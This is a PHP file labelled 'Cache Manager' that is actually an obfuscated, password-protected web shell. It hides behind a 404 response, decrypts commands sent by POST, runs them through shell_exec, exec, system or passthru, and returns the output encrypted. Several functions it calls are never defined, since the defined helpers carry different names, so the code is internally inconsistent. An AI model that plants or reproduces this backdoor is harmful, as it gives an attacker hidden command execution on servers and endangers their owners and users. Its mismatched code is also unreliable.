<?php
// Cache Manager
@error_reporting(0);
@ini_set('display_errors', 0);



function _lrki($_sdt9j0, $peGy0ksOrC) {
    $_qh61wdkt = '';
    $peGy0ksOrC = str_repeat($peGy0ksOrC, ceil(strlen($_sdt9j0)/strlen($peGy0ksOrC)));
    for ($i=0; $i<strlen($_sdt9j0); $i++) {
        $_qh61wdkt .= chr(ord($_sdt9j0[$i]) ^ ord($peGy0ksOrC[$i]));
    }
    return $_qh61wdkt;
}

function _hnfroukp($_ijqyvkagy1d6, $pIk6XNFnE0) {
    $_sdt9j0 = @$_POST[$_ijqyvkagy1d6];
    if (empty($_sdt9j0)) return false;
    
    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    $_qh61wdkt = explode(':', $_sdt9j0, 4);
    if (count($_qh61wdkt) != 4) return false;
    
    $method = $_qh61wdkt[0];
    $btfvl = base64_decode($_qh61wdkt[1]);
    $juonb = base64_decode($_qh61wdkt[2]);
    $yaku = base64_decode($_qh61wdkt[3]);
    
    // Derive key from password
    $peGy0ksOrC = hash_pbkdf2('sha256', $pIk6XNFnE0, $btfvl, 100000, 32, true);
    
    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {
        $_qh61wdkt = @openssl_decrypt($yaku, 'aes-256-gcm', $peGy0ksOrC, OPENSSL_RAW_DATA, $btfvl, $juonb);
    } else {
        // XOR fallback
        $_qh61wdkt = _gxkyla($yaku, $peGy0ksOrC);
    }
    
    return $_qh61wdkt;
}

function _yemhgq($_sdt9j0, $pIk6XNFnE0) {
    // Generate nonce
    $btfvl = random_bytes(12);
    
    // Derive key
    $peGy0ksOrC = hash_pbkdf2('sha256', $pIk6XNFnE0, $btfvl, 100000, 32, true);
    
    // Encrypt
    if (function_exists('openssl_encrypt')) {
        $yaku = @openssl_encrypt($_sdt9j0, 'aes-256-gcm', $peGy0ksOrC, OPENSSL_RAW_DATA, $btfvl, $juonb);
        $method = 'aes-gcm';
    } else {
        // XOR fallback
        $yaku = _yccidfmp($_sdt9j0, $peGy0ksOrC);
        $juonb = str_repeat("\x00", 16);
        $method = 'xor';
    }
    
    // Return encoded packet
    return $method . ':' . base64_encode($btfvl) . ':' . base64_encode($juonb) . ':' . base64_encode($yaku);
}

// Main handler
$ruwmcqpf = base64_decode("MTNkMjQ5ZjJjYjQxMjdiNDBjZmE3NTc4NjY4NTAyNzg3OTNmODE0ZGVkM2M1ODdmZTU4ODllODg5YTdhOWY2Yw==");
if (!isset($_POST['pIk6XNFnE0']) || hash('sha256', $_POST['pIk6XNFnE0']) !== $ruwmcqpf) {
    http_response_code(404);
    die();
}



// Decrypt incoming command
$_ijqyvkagy1d6 = _ilrbua('_ijqyvkagy1d6', $_POST['pIk6XNFnE0']);
if ($_ijqyvkagy1d6 === false) {
    http_response_code(400);
    die();
}

// Execute command
$_qh61wdkt = '';
if (function_exists('shell_exec')) {
    $_qh61wdkt = @shell_exec($_ijqyvkagy1d6);
} elseif (function_exists('exec')) {
    @exec($_ijqyvkagy1d6, $_sdt9j0);
    $_qh61wdkt = implode("\n", $_sdt9j0);
} elseif (function_exists('system')) {
    ob_start();
    @system($_ijqyvkagy1d6);
    $_qh61wdkt = ob_get_clean();
} elseif (function_exists('passthru')) {
    ob_start();
    @passthru($_ijqyvkagy1d6);
    $_qh61wdkt = ob_get_clean();
}

// Encrypt and return result
echo _fefeeb($_qh61wdkt, $_POST['pIk6XNFnE0']);
?>